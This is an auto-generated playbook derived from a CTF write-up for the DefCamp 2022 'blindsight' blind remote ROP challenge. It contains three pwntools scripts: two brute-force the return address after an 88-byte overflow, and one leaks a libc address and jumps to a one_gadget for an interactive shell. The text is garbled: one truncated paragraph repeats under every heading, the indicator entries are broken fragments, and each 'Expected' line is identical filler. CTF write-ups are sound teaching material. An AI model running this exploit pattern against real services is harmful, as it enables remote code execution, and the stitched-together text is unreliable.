# blindsight

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AE6BEEFC0B09B2FE`
> Repository: nobodyisnobody/write-ups
> Original path: DefCamp.CTF.2022/pwn/blindsight/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DefCamp.CTF.2022/pwn/blindsight/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** DefCamp.CTF.2022
**Difficulty:** 

## Description

was a pwn challenge from DefCamp 2022. I got first blood on it (I played with Water Paddler). It was a classic blind remote rop, with no binaries. Well, basicall we first have to find the size of the buffer overflow, if we send more than 88 bytes for input, the program will crash, and the LSB of the return address will be overwritten. Then we write a little script that send all value between 0 to 255 for the lsb and see that various functions we can reach.. what is their output, etc... a script like this can do the job.. (nothing complicated) Ok let's see what we get bruteforcing the LSB of the return address, case LSB =: 0x0a --> print message 'No password for you!\n' 0x0c --> print message

## Concept

was a pwn challenge from DefCamp 2022. I got first blood on it (I played with Water Paddler). It was a classic blind remote rop, with no binaries. Well, basicall we first have to find the size of the buffer overflow, if we send more than 88 bytes for input, the program will crash, and the LSB of the return address will be overwritten. Then we write a little script that send all value between 0 to 255 for the lsb and see that various functions we can reach.. what is their output, etc... a script like this can do the job.. (nothing complicated) Ok let's see what we get bruteforcing the LSB of the return address, case LSB =: 0x0a --> print message 'No password for you!\n' 0x0c --> print message

## Objective

Reproduce the documented solution for blindsight and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Blindsight**,
- Blindsight**, (command 2)
- Blindsight**, (command 3)

## Tools

python, pwntools

## Phases

### analysis: **Blindsight**,

was a pwn challenge from DefCamp 2022. I got first blood on it (I played with Water Paddler). It was a classic blind remote rop, with no binaries. Well, basicall we first have to find the size of the buffer overflow, if we send more than 88 bytes for input, the program will crash, and the LSB of the return address will be overwritten. Then we write a little script that send all value between 0 to 255 for the lsb and see that various functions we can reach.. what is their output, etc... a script

```python3
from pwn import *

for i in range(256):
  p = connect('{target_ip}', 30550)
  print('trying char: '+hex(i))
  p.sendafter('friend?\n' , 'A'*88+chr(i))
  try:
    print(hexdump(p.recv(timeout=2)))
  except:
    print('.')
  p.close()
```

**Expected:** return address will be overwritten.

### analysis: **Blindsight**, (command 2)

was a pwn challenge from DefCamp 2022. I got first blood on it (I played with Water Paddler). It was a classic blind remote rop, with no binaries. Well, basicall we first have to find the size of the buffer overflow, if we send more than 88 bytes for input, the program will crash, and the LSB of the return address will be overwritten. Then we write a little script that send all value between 0 to 255 for the lsb and see that various functions we can reach.. what is their output, etc... a script

```python3
from pwn import *

for i in range(256):
  p = connect('{target_ip}', 30550)
  print('trying char: '+hex(i))
  p.sendafter('friend?\n' , 'A'*88+p8(0xbb)+chr(i))
  try:
    print(hexdump(p.recv(timeout=2)))
  except:
    print('.')
  p.close()
```

**Expected:** return address will be overwritten.

### analysis: **Blindsight**, (command 3)

was a pwn challenge from DefCamp 2022. I got first blood on it (I played with Water Paddler). It was a classic blind remote rop, with no binaries. Well, basicall we first have to find the size of the buffer overflow, if we send more than 88 bytes for input, the program will crash, and the LSB of the return address will be overwritten. Then we write a little script that send all value between 0 to 255 for the lsb and see that various functions we can reach.. what is their output, etc... a script

```python3
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]

libc = ELF('./libc-2.23.so')

host, port = '{target_ip}', '30550'

p = remote(host,port)

# address that return us a chunk of stack, and ask input again (find by bruteforcing address)
test = 0x4006fb

payload = 'A'*88+p64(0x4006fb)

p.sendafter('friend?\n' , payload)

buff = p.recv()
# get libc leak from stack
leak = u64(buff[0x10:0x18])
libc.address = leak - 0x3c5620
print('libc base (could be): '+hex(libc.address))

print(hexdump(buff))

onegadgets = one_gadget('libc.so.6', libc.address)

payload = 'A'*88+p64(onegadgets[1])
p.send(payload)

p.interactive()
```

**Expected:** return address will be overwritten.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `DefCamp.CTF.2022/pwn/blindsight/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DefCamp.CTF.2022/pwn/blindsight/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
